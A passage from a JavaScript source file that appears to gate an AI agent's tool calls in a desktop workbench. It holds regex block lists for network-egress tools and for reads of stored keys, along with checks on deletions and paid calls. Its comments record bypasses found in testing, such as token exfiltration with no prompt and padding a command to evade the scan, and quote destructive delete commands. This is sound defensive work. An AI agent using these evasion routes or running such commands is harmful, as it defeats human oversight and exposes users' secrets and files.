  /\bstart-bitstransfer\b/i, /\bbitsadmin(?:\.exe)?\b[^\n]{0,80}?\/transfer/i, /\bcertutil(?:\.exe)?\b[^\n]{0,120}?-urlcache/i,
  /\bnet\.webclient\b/i, /\bnet\.webrequest\b/i, /\bnet\.http\.httpclient\b/i, /\bnet\.sockets\.tcpclient\b/i,
  // curl / wget(含 .exe;GET 同样能带数据出去,所以不论方法)
  /\bcurl(?:\.exe)?\b/i, /\bwget(?:\.exe)?\b/i,
  // python:urllib.request / urllib2 / urlopen、requests、http.client / httplib、httpx、aiohttp、裸 socket、ftplib / smtplib / paramiko
  /\burllib\.request\b/i, /\burllib2\b/i, /\burlopen\s*\(/i, /\bfrom\s+urllib\s+import\s+[^\n]*\brequest\b/i,
  /\b(?:import|from)\s+requests\b/i, /\brequests\.(?:get|post|put|patch|delete|head|request|session)\b/i,
  /\bhttp\.client\b/i, /\bhttplib\b/i, /\bhttpx\b/i, /\baiohttp\b/i, /\bsocket\.(?:socket|create_connection)\b/i,
  /\bftplib\b/i, /\bsmtplib\b/i, /\bparamiko\b/i,
  // node:fetch(、http(s).request / .get(、require/import 'http' 'https' 'net' 'tls' 'dgram' 'http2'、axios、node-fetch、XMLHttpRequest、net.connect
  /\bfetch\s*\(/i, /\bhttps?\.(?:request|get)\s*\(/i,
  /\brequire\s*\(\s*['"](?:node:)?(?:https?|net|tls|dgram|http2)['"]\s*\)/i,
  /\bimport\b[^\n]{0,80}?\bfrom\s+['"](?:node:)?(?:https?|net|tls|dgram|http2)['"]/i,
  /\baxios\b/i, /\bnode-fetch\b/i, /\bXMLHttpRequest\b/i, /\bnet\.(?:connect|createConnection)\s*\(/i,
  // 命令行外联:nc / ncat / netcat / socat、scp / sftp / ftp / tftp、ssh <主机>(管道外传 `cat f | ssh host 'cat > x'`)、rsync 到远端、nslookup / Resolve-DnsName(DNS 外传)
  /\b(?:nc|ncat|netcat|socat)(?:\.exe)?\b/i, /\b(?:scp|sftp|ftp|tftp)(?:\.exe)?\b/i, /\bssh(?:\.exe)?\s+\S/i,
  /\brsync\b[^\n]{0,200}?(?:\s[\w.@-]+@[\w.-]+:|rsync:\/\/)/i, /\b(?:nslookup|resolve-dnsname)\b/i,
]);
// 读如意数据根里的密钥 / 状态文件:runtime.json(WCW token)、<数据根>\config.json(明文 provider 密钥)及其备份族、会话 / 记忆 / 计费 / 审计 / 管家 / 事项 / 调度。
// 文件工具层早已把这些封死(03 isSensitiveDataPath),但 exec 工具(script_run / powershell_run)直接读盘,实测把 token 读出来 POST 到外部端口全程零弹窗。
// 单独的 `config.json` 在普通工程里太常见,所以只认「数据根目录名后面跟着这些名字」「runtime.json」「config.json 备份族」与数据根 / token 的环境变量名。
const STEWARD_DATAROOT_STATE = '(?:sessions|memory|usage|logs|steward|missions|scheduler|engine-transcripts|claude-settings-sync)\\b';
const STEWARD_DATAROOT_TAIL = `[^\\n]{0,160}?(?:\\b(?:config|runtime)\\.json\\b|[\\\\/'"\\s,]${STEWARD_DATAROOT_STATE})`;
// A command that names the data folder is asked about, unless the next part of the path is a folder with things of the user (OPEN).
// OWN: what 03 isSensitiveDataPath keeps from the file tools (unit/auto-exec-egress-gate compares the lists). OWN and a pattern or
// short name count only directly below the folder: helpers work in agent-worktrees, where a project has its own "generated" and
// "migrations". SEP: the ways to join two parts, also as in ('a', 'b') and 'a' / 'b'. GENERATION: where converted data keeps the same
// folders. The works of components lie beside the folder and hold no keys, so they are not meant.
const STEWARD_DATAROOT_SEP = `(?:['"]?[\\\\/]{1,16}['"]?|['"][\\s,+)\\\\/]{1,8}['"])`;
const STEWARD_DATAROOT_OWN = `(?:${['config.json', 'runtime.json', 'sessions', 'memory', 'usage', 'logs', 'generated', 'agent-runs', 'hyperlink', 'steward', 'missions', 'scheduler',
  'migrations', 'engine-transcripts.json', 'credential-vault-v1.json', 'credential-import-v1.json', 'mcp-consumers-v1.json', 'privacy-scopes', 'external-bot-credentials.json', 'external-bots',
  'desktop', 'gemma2-resident-owners', 'work-data-key-v1.json', 'key-rewrap-backups', 'locked-from-backup', 'locked-from-backup-2', 'locked-from-backup-3', 'not-converted', 'quarantine-v1',
  'kimi-mcp-sync.json', 'composer-drafts.json'].join('|').replace(/\./g, '\\.')})(?![\\w-])`;
const STEWARD_DATAROOT_CHILD = `(?:\\.[\\\\/]{1,16}){0,8}(?:${STEWARD_DATAROOT_OWN}|[^\\\\/\\s'"]{0,80}(?:[*?[{]|~\\d))`;
const STEWARD_DATAROOT_GENERATION = `(?:${STEWARD_DATAROOT_SEP}\\.work-data${STEWARD_DATAROOT_SEP}generations${STEWARD_DATAROOT_SEP}[\\w-]{1,80}(?![\\w.~*?[{-]))?`;
const STEWARD_DATAROOT_USERS = '(?:uploads|skills|playbooks|webcache|checkpoints|agent-worktrees)(?![\\w.~*?[{-])';
const STEWARD_DATAROOT_OPEN = STEWARD_DATAROOT_GENERATION + STEWARD_DATAROOT_SEP + STEWARD_DATAROOT_USERS;
const STEWARD_DATAROOT_NAME = '(?:\\.ruyi-workbench|\\.win-claude-workbench|\\.(?:ruyi|win-cl)[\\w-]*[*?][\\w*?-]*|\\b(?:ruyi-w|win-cl)~\\d)';
const STEWARD_AUTO_ASK_DATAROOT_PATTERNS = Object.freeze([
  /\bruntime\.json\b/i,
  new RegExp('(?:\\.ruyi-workbench|\\.win-claude-workbench)' + STEWARD_DATAROOT_TAIL, 'i'),
  new RegExp(`${STEWARD_DATAROOT_NAME}(?![\\w-])(?!${STEWARD_DATAROOT_OPEN})`, 'i'),
  // Names that only these files have, wherever they are named, and the same files in a plain backup (13bm: Ruyi-<date>.tar.gz, data/…).
  // Other names in data/ say nothing: many projects pack data/*.csv or data/logs.
  /\b(?:workbench\.(?:memory-)?mcp[\w.-]{0,80}|kimi-mcp-sync|mcp-consumers-v1|credential-(?:vault|import)-v1|external-bot-credentials|work-data-key-v1)\.json\b/i,
  new RegExp(`\\btar(?:file|\\.exe)?\\b[^\\n]{0,200}?(?:\\bdata[\\\\/]{1,4}(?:\\.[\\\\/]{1,4}){0,8}config\\.json(?![\\w-])|\\bruyi-\\d{8}-)`, 'i'),
  /\bconfig\.json\.(?:prev|bak)/i,
  /\b(?:RUYI_HOME|WIN_CLAUDE_WORKBENCH_HOME|WCW_TOKEN)\b/,
]);
// 这两张表只扫【命令类】工具的入参。编排类工具(orchestrate_agents / spawn_agent)的入参是给子代理的任务描述文字 —— 「重构一下 fetch( ) 封装」「用 curl 测接口」
// 在那里是散文,不是命令;子代理自己的每一步工具调用在它自己的回合里照样过闸。
const STEWARD_AUTO_ASK_PROSE_TOOLS = Object.freeze(['orchestrate_agents', 'spawn_agent']);
// 3.1 发布前复核:media_generate 不带 taskId = 一次新的付费生成提交。钱花出去收不回,图片 / 语音 / 音效连任务号都没有。
// 智能自动档对它恒停下来问(07 nativeToolGate),管家在【任何档位】都不替用户批(13l steward_decide,排在永久豁免与
// 代批十道闸之前 —— 代批闸放得行的类别也不能把它带过去)。判据只住这里,两边同读。带非空 taskId = 续取已提交的任务,
// 不产生新计费,口径不变。工具名按裸名认(MCP 前缀形态同样算,宁可多问)。返回 '' / 'paid_generation'。
// 经 tool_invoke_* 代叫的、批量派发里的每一步,都按真正要跑的那个工具判(stewardExemptCallTree):修前
// tool_invoke_exec {name:'media_generate'} 在智能自动下直接放行。
// resolve(可选):名字 → 桥接路由 {serverId, toolName}。闸门知道这次到底会跑哪个工具,就按那个判(模型常丢掉前缀直接叫原名);
// 没有路由可查的地方(管家看一条待决)按名字判,原名撞上了就当要花钱,宁可多问。
function stewardPaidSubmissionReason(toolName, input, resolve = null) {
  return stewardExemptCallTree(toolName, input).leaves.some(call => stewardPaidCall(call.name, call.input, resolve)) ? 'paid_generation' : '';
}
function stewardPaidCall(toolName, input, resolve) {
  const bare = String(toolName == null ? '' : toolName).replace(/^.*__/, '');
  // 组件在 HyperLink 声明里写了 paid 的提交工具,同样是新的付费提交(状态查询不算)。判据住 04k,由 07 接进来:按服务器加原名认,不切名字。
  if (bare !== 'media_generate') return StewardHooks.paidTool?.(resolve?.(toolName) || toolName) === true;
  const taskId = input && typeof input === 'object' && !Array.isArray(input) ? input.taskId : undefined;
  return !(typeof taskId === 'string' && taskId !== '');
}
// 返回 '' / 'egress' / 'dataroot' / 'self'(同时命中报 dataroot —— 读密钥更要紧)。toolName 可缺省(= 扫)。self(4.0):点到如意自己的接口或页面(13g)—— 那里分不出来的是用户本人还是一条命令。
function stewardAutoAskSensitiveKind(toolName, input) {
  if (input == null) return '';
  const bare = String(toolName == null ? '' : toolName).replace(/^.*__/, '');
  if (STEWARD_AUTO_ASK_PROSE_TOOLS.includes(bare)) return '';
  // 工作目录排在前面读:模型多半先写 command 后写 cwd,原样摊平时「在数据根里读 config.json」就认不出来。
  const composed = stewardExemptInputText(stewardCwdFirst(input)).slice(0, STEWARD_EXEMPT_INPUT_CHARS);
  if (!composed) return '';
  if ([...STEWARD_AUTO_ASK_DATAROOT_PATTERNS, ...(StewardHooks.dataRootPatterns?.() || [])].some(pattern => pattern.test(composed))) return 'dataroot';
  // A data folder with another name, named as a whole. As a working folder alone it says nothing about what the command reads.
  if (StewardHooks.dataRootOther?.()?.itself?.test(stewardAutoAskEgressText(input))) return 'dataroot';
  if (stewardDataRootReached(toolName, input)) return 'dataroot';
  if (StewardHooks.ownServer?.(composed)) return 'self';
  // 第三波(复核 #8):网络外发那张表【不】看工作目录这一叶子 —— cwd 是 `D:\src\curl` / `axios` / `httpx` 的人,每条无害命令都不该因为目录名里有 curl 而停问。
  // 命令本身写在别的叶子里照扫;读数据根那张表仍看 cwd(目录就在数据根里时,相对路径的 config.json 也要认)。
  const egressText = stewardAutoAskEgressText(input);
  if (egressText && STEWARD_AUTO_ASK_EGRESS_PATTERNS.some(pattern => pattern.test(egressText))) return 'egress';
  return '';
}
const STEWARD_AUTO_ASK_CWD_KEY_RE = /^(?:cwd|workdir|working_?dir(?:ectory)?)$/i;
// Does a path of the command come back to the data folder: "<data>\uploads\..", "cd <data>\uploads" and on a later line
// "..\config.json", or "..\..\generated\x.json" from the working copy of a helper? Every path is followed part by part and counted in
// folders below the data folder (0), so "..\migrations" inside such a copy is not meant. A rule over text, like the ones above.
// folder: where the command runs when it does not say so itself.
const STEWARD_DATAROOT_MARK = '\u0001';   // stands for the data folder in the text
const STEWARD_DATAROOT_MINE_RE = new RegExp('^' + STEWARD_DATAROOT_OWN, 'i'), STEWARD_DATAROOT_USERS_RE = new RegExp('^' + STEWARD_DATAROOT_USERS, 'i');
const STEWARD_PATH_MOVE_RE = /(?:^|[^\w-])(?:cd|chdir|pushd|sl|(?:set|push)-location|setcurrentdirectory)(?![\w-])[^\n;|&]{0,80}$/i;
const STEWARD_PATH_TOKENS = Object.freeze([/"([^"\n]*)"|'([^'\n]*)'|[^\s'"`;|&,()<>=]+/g, /[^\s'"`;|&,()<>=]+/g]);   // with spaces inside quotes, and without
function stewardDataRootReached(toolName, input, folder = '') {
  const other = StewardHooks.dataRootOther?.()?.place;
  return [[STEWARD_DATAROOT_NAME + '(?![\\w-])', true], ...(other ? [[other, false]] : [])].some(([place, usual]) => {
    const root = new RegExp(place + STEWARD_DATAROOT_GENERATION, 'giu'), mark = part => part.slice(0, STEWARD_EXEMPT_INPUT_CHARS).replace(root, STEWARD_DATAROOT_MARK);
    return stewardExemptCallTree(toolName, input).leaves.some(call => {
      const fields = call.input && typeof call.input === 'object' && !Array.isArray(call.input) ? Object.entries(call.input) : [['', call.input]];
      const own = fields.find(([key, value]) => STEWARD_AUTO_ASK_CWD_KEY_RE.test(key) && typeof value === 'string' && value.trim())?.[1].trim() || '';
      const cwd = mark(own && !/^(?:[\\/~$%]|[a-z]:)/i.test(own) && folder ? folder + '/' + own : own || String(folder || ''));
      const parts = [];
      stewardExemptInputText(fields.filter(([key]) => !STEWARD_AUTO_ASK_CWD_KEY_RE.test(key)).map(([, value]) => value), 0, null, parts);
      const texts = parts.map(mark), start = cwd.includes(STEWARD_DATAROOT_MARK) ? stewardPathDepth(cwd.slice(cwd.lastIndexOf(STEWARD_DATAROOT_MARK) + 1), 0, usual) : NaN;
      if (start === true) return true;
      if (Number.isNaN(start) && !texts.some(part => part.includes(STEWARD_DATAROOT_MARK))) return false;
      const joined = texts.map(part => part.replace(/['"][\s,+)\\/]{1,8}['"]/g, '/'));   // 'a', 'b' and 'a' + '\b'
      return [texts, joined].some(list => STEWARD_PATH_TOKENS.some(tokens => stewardPathsReach(list, tokens, start, usual)));
    });
  });
}
function stewardPathsReach(texts, tokens, start, usual) {
  let at = start, lowest = NaN;   // where the command works, and the highest folder below the data folder that it names
  for (const part of texts) for (const found of part.matchAll(tokens)) {
    const token = (found[1] ?? found[2] ?? found[0]).replace(/^[{@!]+|[}\]]+$/g, ''), cut = token.lastIndexOf(STEWARD_DATAROOT_MARK);
    if (/^(?:popd|pop-location)$/i.test(token)) at = start;
    if (cut < 0 && /^(?:-|~|[a-z]:)|^[\\/](?!\.\.)/i.test(token)) continue;   // an option, or a place that is written out
    const before = part.slice(Math.max(0, found.index - 100), found.index), moves = STEWARD_PATH_MOVE_RE.test(before);
    // A name for a folder: $d\.., %D%\.., d + '\..', chdir(d).
    const named = cut < 0 && (/^(?:[$%\\/]|\w+\})/.test(token) || moves && before.endsWith('(') && found[0] === token);
    const here = Number.isNaN(at) || named && !(Number.isNaN(lowest) && token.includes('..')) ? lowest : at;
    // One folder below the data folder, "..\x" can only mean the data folder. Deeper it may be a line of code that the command writes to a file.
    const depth = cut >= 0 ? stewardPathDepth(token.slice(cut + 1), 0, usual) : stewardPathDepth(named ? token.replace(/^[^\\/]*/, '') : token, here, usual && here === 1);
    if (depth === true) return true;
    if (cut >= 0 && !(depth >= lowest)) lowest = depth;
    if (moves && !Number.isNaN(depth)) at = depth;
  }
  return false;
}
// The depth a path ends at, or true when it comes back to the data folder itself, to a pattern there or to what Ruyi keeps in it.
function stewardPathDepth(text, depth, usual) {
  const steps = text.split(/[\\/]+/).filter(step => step && step !== '.');
  let back = depth === 0 && (/[\\/]/.test(text) || /\.json\b/i.test(text));
  for (const [i, step] of steps.entries()) {
    if (step === '..') {
      depth -= 1; back = true;
      if (depth <= 0 && i === steps.length - 1) return true;
    } else {
      if (back && depth <= 0 && (/[*?[{]|~\d/.test(step) || depth === 0 && (STEWARD_DATAROOT_MINE_RE.test(step) || usual && !STEWARD_DATAROOT_USERS_RE.test(step)))) return true;
      depth += 1;
    }
  }
  return depth;
}
// The own copy of a helper lies in the data folder, and its commands run there whether they name the folder or not. The gate sees only what
// the command says, so this looks once more when the place is known (08). A refusal, not a question: a helper cannot ask.
function stewardHelperPlace(place, mode, tier, toolName) {
  if (place.refusal || mode !== 'auto' || tier !== 'exec' || !stewardDataRootReached(toolName, place.args, place.dir)) return place;
  return { ...place, refusal: { ok: false, code: 'data_folder', error: `这条命令没有执行:它从你的工作副本退到了如意的数据目录。路径请留在副本里。 / Not run: a path in this command leaves your copy of the project and reaches Ruyi's data folder. Keep the paths inside your copy.` } };
}
function stewardCwdFirst(input) {
  if (!input || typeof input !== 'object' || Array.isArray(input)) return input;
  const rank = ([key]) => STEWARD_AUTO_ASK_CWD_KEY_RE.test(key) ? 0 : 1;
  return Object.entries(input).sort((a, b) => rank(a) - rank(b)).map(([, value]) => value);
}
function stewardAutoAskEgressText(input) {
  const base = (input && typeof input === 'object' && !Array.isArray(input))
    ? Object.fromEntries(Object.entries(input).filter(([key]) => !STEWARD_AUTO_ASK_CWD_KEY_RE.test(key)))
    : input;
  return stewardExemptInputText(base).slice(0, STEWARD_EXEMPT_INPUT_CHARS);
}
// 第三波(复核 #4):上面所有判据(五类豁免 / 间接构造 / 外发 / 数据根)都只看摊平文本的前 STEWARD_EXEMPT_INPUT_CHARS 个字符。命令前面垫 4000 个空格,
// 后面的 curl / git push / Remove-Item -Recurse 就没人看了 —— 窗口之后的内容【没被检查过】不等于【安全】。所以非编排类的命令工具,摊平文本超过窗口
// (或嵌套过深 / 摊平时被截)就当「没扫全」,智能自动档停下来问。编排类(任务描述是散文,子代理每一步自己过闸)不受此限。
function stewardAutoAskScanIncomplete(toolName, input) {
  if (input == null) return false;
  const bare = String(toolName == null ? '' : toolName).replace(/^.*__/, '');
  if (STEWARD_AUTO_ASK_PROSE_TOOLS.includes(bare)) return false;
  const scanNote = { truncated: false };
  const full = stewardExemptInputText(input, 0, scanNote);
  return scanNote.truncated || full.length > STEWARD_EXEMPT_INPUT_CHARS;
}
// 智能自动停下来问的原因(给子代理的拒绝文案 / 日志用):命中哪一类就说哪一类;没有命中返回 ''。
function stewardAutoAskReason(toolName, input) {
  if (input == null && !toolName) return '';
  if (stewardPaidSubmissionReason(toolName, input)) return '新的付费生成提交,会向服务商计费';
  const hit = stewardExemptReason(toolName, input);
  if (hit) return hit.category && STEWARD_EXEMPT_CATEGORY_LABELS[hit.category] ? STEWARD_EXEMPT_CATEGORY_LABELS[hit.category] : '高风险工具';
  if (stewardAutoAskIndirect(input)) return '命令是拼接 / 编码 / 求值出来的,看不出真正要跑什么';
  const kind = stewardAutoAskSensitiveKind(toolName, input);
  if (kind === 'dataroot') return '点到了如意的数据目录,或可能退回到那里(里面有密钥和状态文件)';
  if (kind === 'egress') return '会访问外部网络';
  if (kind === 'self') return '会碰到如意自己的接口或页面';
  if (stewardAutoAskScanIncomplete(toolName, input)) return '命令文本过长,超出了安全检查的范围';
  return '';
}
// 107-S1 ③(46 号文 §5 ⑦b H2 实验 E1):**删数据类只在目标是相对路径时才可代批**。
// 实测 `Remove-Item C:\Users -Recurse -Force`、`rm -rf /home/me/notes`、
// `Remove-Item $env:USERPROFILE\Documents -Recurse` 全是 `delete_data / floor:false` 且可代批 ——
// 修前那八道闸里没有一道看路径,而灾难性删除那张表只认【整段就是根】的目标(`C:\`、`~`、`/`),
// `C:\Users` 后面还跟着路径字符,所以它一条都不咬。
// 这条判据【是词法的、保守的】:06i 零 require,拿不到 path 模块、拿不到会话 cwd、拿不到工作区表,
// 所以它【证不出「删的东西在工作夹里」】—— 它只能证「这条命令没有写出任何绝对或家目录起点的目标」。
// 4.0: 删线程文件夹外面的,哪一档都要用户自己点头。`..`(爬出去)、换盘、家目录的别的写法由下面的 stewardDeletesAway 逐句判;调用自己带的工作目录在别处的、
// 常驻终端先前 cd 去了别处的,由 13g stewardRunsElsewhere 判。还看不出来的:目标放在变量里。
// 【按叶子判,不按摊平后的整段判】:摊平文本把 input 的【所有】字符串值用空格接起来,而
// `powershell_run{command:'Remove-Item .\tmp -Recurse', cwd:'C:\…\work'}` 是常态 —— 拿整段判会把
// 每一条「线程清自己临时目录」都误判成绝对目标(B2 的主用例),那是把判据做成了「谁传 cwd 谁不许代批」。
// 所以:逐个叶子串看,只有【自己就命中删数据正则】的那个叶子里的绝对形态才算目标。
// 一个叶子都没能复现删数据命中(命中是跨叶子拼出来的 argv 形态,如 ['Remove-Item','C:\Users','-Recurse'])
// → 判不出目标在哪个词上,按最坏情况算(fail-closed)。
const STEWARD_EXEMPT_ABSOLUTE_TARGET = /(?:[a-z]:[\\/]|\\\\[a-z0-9._$-]|(?:^|[\s"'(=;|])\/(?:[a-z0-9._-]{2,}|[a-z0-9._-]*\/)|(?:^|[\s"'(=;|])~(?:[\\/]|$)|\$env:|\$home\b|%[a-z_][a-z0-9_]*%)/i;
// 4.0: does a deletion in this text reach out of the folder that the command starts in? Statement by statement: where a `cd` before it has gone, and how far up the
// paths of the deletion itself climb. `rm -rf build; cmake -S .. -B build` and `cd sub && rm -rf build && cd ..` stay inside, `cd ..; rm -rf x` does not.
const STEWARD_AWAY_PLACE = /(?:^|[\s"'(;&|=])[a-z]:(?=[\s"';&|)]|$)|(?:^|[\s"'(=])(?:~|\/)(?=[\s"'|);&]|$)|(?:^|\s)\\(?=[\w.$])|\$\{?(?:home|userprofile|homepath|homedrive|oldpwd|onedrive|appdata|localappdata|tmpdir|profile|programdata|programfiles|systemroot|windir)\b|\$\(\s*dirname\b|\bsplit-path\b[^;|\n]{0,60}?(?:\$\{?pwd\b|\.\/(?=[\s"')]|$)|get-location\b|\(pwd\)|\bgl\))/i;
const STEWARD_AWAY_CODE = new RegExp(['\\bhomedir\\s*\\(', '\\.home\\s*\\(\\s*\\)', '\\bexpanduser\\b', '\\bgetfolderpath\\b', '\\bspecialfolder\\b', '\\bgettempdir\\s*\\(', '\\btmpdir\\s*\\(', '\\bpardir\\b',
  '\\bdirname\\s*\\(\\s*(?:os\\.getcwd|process\\.cwd|__dirname)\\b', '(?:\\bcwd\\s*\\(\\s*\\)|\\bpath\\s*\\(\\s*(?:[\'"]\\.?[\'"]\\s*)?\\)(?:\\.(?:resolve|absolute)\\s*\\(\\s*\\))?)\\.parent\\b',
  '(?:\\benviron(?:\\.get)?\\s*[\\[(]|\\bgetenv\\s*\\(|\\bprocess\\.env(?:\\.|\\s*\\[))\\s*[\'"]?(?:home|userprofile|homepath|te?mp|tmpdir|(?:local)?appdata|onedrive|programdata|programfiles|public|systemroot|windir)\\b'].join('|'), 'i');   // a script that asks for the folder of the person, whatever it does with it
const STEWARD_GOES_TO = /(?:^|[\s"'({])(?:(?:cd|chdir)(?=[.\\/])|(?:cd|chdir|pushd|push-location|set-location|sl)(?:\s+(?:\/d\b|-(?:literal)?path\b:?))*(?:\s+|$))("[^"]*"|'[^']*'|[^\s"')}]*)/i;
const STEWARD_GOES_TO_CODE = /\b(?:chdir|set_?current_?directory)\s*\(\s*(?:\w*path\s*\(\s*)?["'`]?([^"'`)]*)/i;
// What is given a name here and may be taken away further on: `$t = "..\x"; Remove-Item $t`, `for d in ../a ../b; do rm -rf $d`.
const STEWARD_NAMES_A_PLACE = /^\s*(?:(?:do|then|set|let|const|var|export)\s+)?(?:\$(?:\w+:)?(\w+)|([A-Za-z_]\w*))\s*=(?!=)|\b(?:for|foreach)\s*\(?\s*\$?(\w+)\s+in\b/i;
// The top of the repository and the folder of the script: taken for the folder of the thread, as they always were.
const STEWARD_STILL_HERE = /"?\$\(\s*(?:git\s+rev-parse\s+--show-toplevel|dirname\s+(?:--\s+)?"?\$(?:0|\{?BASH_SOURCE(?:\[0\])?\}?)"?)\s*\)"?|%~dp0|\$PSScriptRoot\b/gi;
function stewardDeletesAway(text, deletes) {
  text = text.replace(STEWARD_STILL_HERE, './');
  if (STEWARD_AWAY_CODE.test(text)) return true;
  let depth = 0, away = false, found = false; const named = [];
  // A part that is filled in only when it runs counts for no step down: `$PWD/../x` is outside.
  const climb = path => { let at = depth, low = at; for (const step of path.split(/[\\/]+/)) { if (step === '..') at--; else if (step && step !== '.' && !/^[$%`(]/.test(step)) at++; low = Math.min(low, at); } return { at, low }; };
  const leaves = said => STEWARD_AWAY_PLACE.test(said) || said.split(/[\s"'()=,;{}|`]+/).some(word => /(?:^|[\\/])\.\.(?:[\\/]|$)/.test(word) && climb(word).low < 0);
  for (const said of text.split(/\r?\n|;|&/)) {
    if (/^\s*[a-z]:\s*$/i.test(said)) { away = true; continue; }
    if (/^\s*(?:popd|pop-location)\b/i.test(said)) { depth = Math.min(depth, 0); continue; }
    const went = STEWARD_GOES_TO.exec(said) || STEWARD_GOES_TO_CODE.exec(said), gone = deletes(said);
    if (went && !gone) {
      const to = went[1].replace(/["']/g, '').trim().replace(/^(?:\$[({]?pwd\b[)}]?|%cd%)/i, '.');
      // Nothing, `-`, or what only the shell can work out: where it is then cannot be told.
      if (!to || /^(?:-$|[$%`(@\\/]|[a-z]:)/i.test(to) || STEWARD_AWAY_PLACE.test(' ' + to) || climb(to).low < 0) away = true;
      else depth = said.includes(')') ? Math.min(depth, climb(to).at) : climb(to).at;
      continue;
    }
    if (depth > 0 && said.includes(')')) depth = 0;   // a `( cd sub … )` is over
    if (!gone) { const name = leaves(said) && STEWARD_NAMES_A_PLACE.exec(said); if (name) named.push(name[1] || name[2] || name[3]); continue; }
    found = true; if (away || leaves(said) || named.some(name => new RegExp(`(?:^|\\W)${name}(?:\\W|$)`, 'i').test(said))) return true;
  }
  return !found && (away || leaves(text));   // the deletion is only seen in the whole of it
}
// Called for a shell that stays open, with what was typed into it before.
function stewardSentAway(before, text) { return stewardDeletesAway(`${before}\n${text}`, said => STEWARD_EXEMPT_CONTENT_GROUPS.some(group => group.category === 'delete_data' && (group.shellHeads ? stewardSingleDeleteTest(said, group.patterns, false, null) : group.patterns.some(pattern => pattern.test(said))))); }
// 3.1 复核第二轮:入参是【真正要跑的那几个调用】(stewardExemptCallTree 的 leaves:直调就是它自己;tool_invoke_* 是代叫的目标;
// ACC batch_actions / macro_run 是每一步),逐个调用摊平出叶子、按那个调用自己的口径(单文件删除那组对散文 / 载荷工具不适用、
// 声明了非 shell 语言的脚本不按命令头判)判「删除写在哪个叶子上」。直调时叶子与修前那份摊平逐个相同(只看摊平窗口之内的,
// 与单文件删除那组同一个预算,见 stewardSingleDeleteLeafTexts;窗口之外的没人看过,scannedFully:false 已让管家不代批)。
function stewardExemptAbsoluteDeleteTarget(leafCalls) {
  let located = false;
  const absolute = stewardSingleDeleteLeafTexts(leafCalls, (call, cmdText, leafParts) => {
    const single = stewardSingleDeleteApplies(call && call.name);
    const nonShellCode = stewardExemptNonShellCode(call && call.input);
    const dialects = stewardShellToolDialects(call && call.name);
    const deletes = part => STEWARD_EXEMPT_CONTENT_GROUPS.some(group => group.category === 'delete_data'
      && (group.shellHeads ? single && stewardSingleDeleteTest(part, group.patterns, nonShellCode, null, dialects) : group.patterns.some(pattern => pattern.test(part))));
    for (const part of leafParts) {
      if (typeof part !== 'string' || part === '' || !deletes(part)) continue;
      located = true;
      if (STEWARD_EXEMPT_ABSOLUTE_TARGET.test(part) || stewardDeletesAway(part, deletes)) return true;
      // 3.1 走查:Clear-RecycleBin(删数据组新补的一条)删的是整台机器的回收站,没有「相对工作夹」的目标可言 —— 与绝对目标同判,不代批。
      if (/\bclear-recyclebin\b/i.test(part)) return true;
    }
    return false;
  }, false);
  return absolute || !located;
}
const STEWARD_EXEMPT_INPUT_CHARS = 6000;   // 命令文本扫描的硬顶(超长 input 不该让判据变慢)。4.0 起 6000:四千字的平常命令(here-string、长的提交说明)连同转义、别的入参一起看得全
const STEWARD_EXEMPT_INPUT_DEPTH = 8;
// 把待决 input 里的【全部字符串值】摊平成一段文本。不按键名白名单取:命令可能藏在 command/script/args/
// argv/input 任何一个键下(不同 MCP 服务器命名不一),漏一个键就是漏一整类绕过。
// 127 波 2-quater B1 ②:第三个参数 scanNote 是可选的「截断回执」—— 传一个对象进来,凡是触发过字数 break
// 或深度截断(超过深度的非空字符串 / 对象被静默跳过),就在它上面置 truncated:true。返回的文本一个字不变;
// 不传就与修前逐字节相同。深度截断按保守口径记:超深的那一层哪怕是空对象也算「没扫全」。
// 107-S1 ③:第四个参数 scanParts 是可选的【叶子收集器】—— 传一个数组进来,摊平时经过的每一个非空字符串值
// 原样推进去(顺序即遍历顺序)。返回的文本仍然一个字不变;不传就与修前逐字节相同。给
// stewardExemptAbsoluteDeleteTarget 用:它要判「绝对目标写在哪个词上」,而摊平后的整段分不出
// `command` 与 `cwd` 的边界(头注里那条误判)。
function stewardExemptInputText(input, depth = 0, scanNote = null, scanParts = null) {
  if (input == null) return '';
  if (depth > STEWARD_EXEMPT_INPUT_DEPTH) {
    if (scanNote && (typeof input === 'string' ? input !== '' : typeof input === 'object')) scanNote.truncated = true;
    return '';
  }
  if (typeof input === 'string') {
    if (scanParts && input !== '') scanParts.push(input);
    return input;
  }
  if (typeof input === 'number' || typeof input === 'boolean') return '';
  if (Array.isArray(input)) {
    const parts = [];
    for (const item of input) {
      parts.push(stewardExemptInputText(item, depth + 1, scanNote, scanParts));
      if (parts.join(' ').length > STEWARD_EXEMPT_INPUT_CHARS) { if (scanNote) scanNote.truncated = true; break; }
    }
    return parts.join(' ');
  }
  if (typeof input === 'object') {
    const parts = [];
    for (const value of Object.values(input)) {
      parts.push(stewardExemptInputText(value, depth + 1, scanNote, scanParts));
      if (parts.join(' ').length > STEWARD_EXEMPT_INPUT_CHARS) { if (scanNote) scanNote.truncated = true; break; }
    }
    return parts.join(' ');
  }
  return '';
}
// 117m-A3（对抗审查：A1 把这条判据接成了【原生闸门】的高风险判据后暴露的缺口）：
// 上面那两道判据都只看【文本】—— 工具名字面量与命令行文本。可对外动作不一定长成命令行：
//   · `http_request{method:'POST', url, body}` —— 它就是 `curl -X POST`，只是参数是字段不是命令行；
//   · `mcp_configure` —— 注册一个任意 stdio MCP server 等于任意代码执行。
// 116-3 那一刀只补了命令文本一路，当时这条判据只给 steward_decide 用（漏判的后果是“管家替你按”）；
// 117m 起它同时是「全自动」档自己的免检线，漏判的后果变成“根本不问就发出去”—— 所以补上第三道：
// 结构化入参里的写型 HTTP 方法。只放行公认的读方法（GET/HEAD/OPTIONS）与没写 method 的调用（默认 GET）；
// 其余一律当对外写。宁可误判成「要人按」—— 与上两道同一条纪律。
const STEWARD_EXEMPT_READ_METHODS = Object.freeze(['GET', 'HEAD', 'OPTIONS']);
function stewardExemptStructuredWrite(input) {
  if (!input || typeof input !== 'object' || Array.isArray(input)) return false;
  const method = String(input.method == null ? '' : input.method).trim().toUpperCase();
  if (!method) return false;
  return !STEWARD_EXEMPT_READ_METHODS.includes(method);
}
// 3.1 走查复核 #2(与 A3 那道结构化对外写同一个模具):删除也不一定长成命令行。内置桌面 MCP 的
// `ai-computer-control__delete_file {path:'D:\\Photos', confirm:true}` 是 exec 档,入参只有一个路径,一条命令正则都不命中 ——
// 智能自动下直接放行,ACC 那边 os.remove / shutil.rmtree 直接删(不进回收站),工作夹外的目标与整个文件夹又都不进检查点:不问、也撤不回。
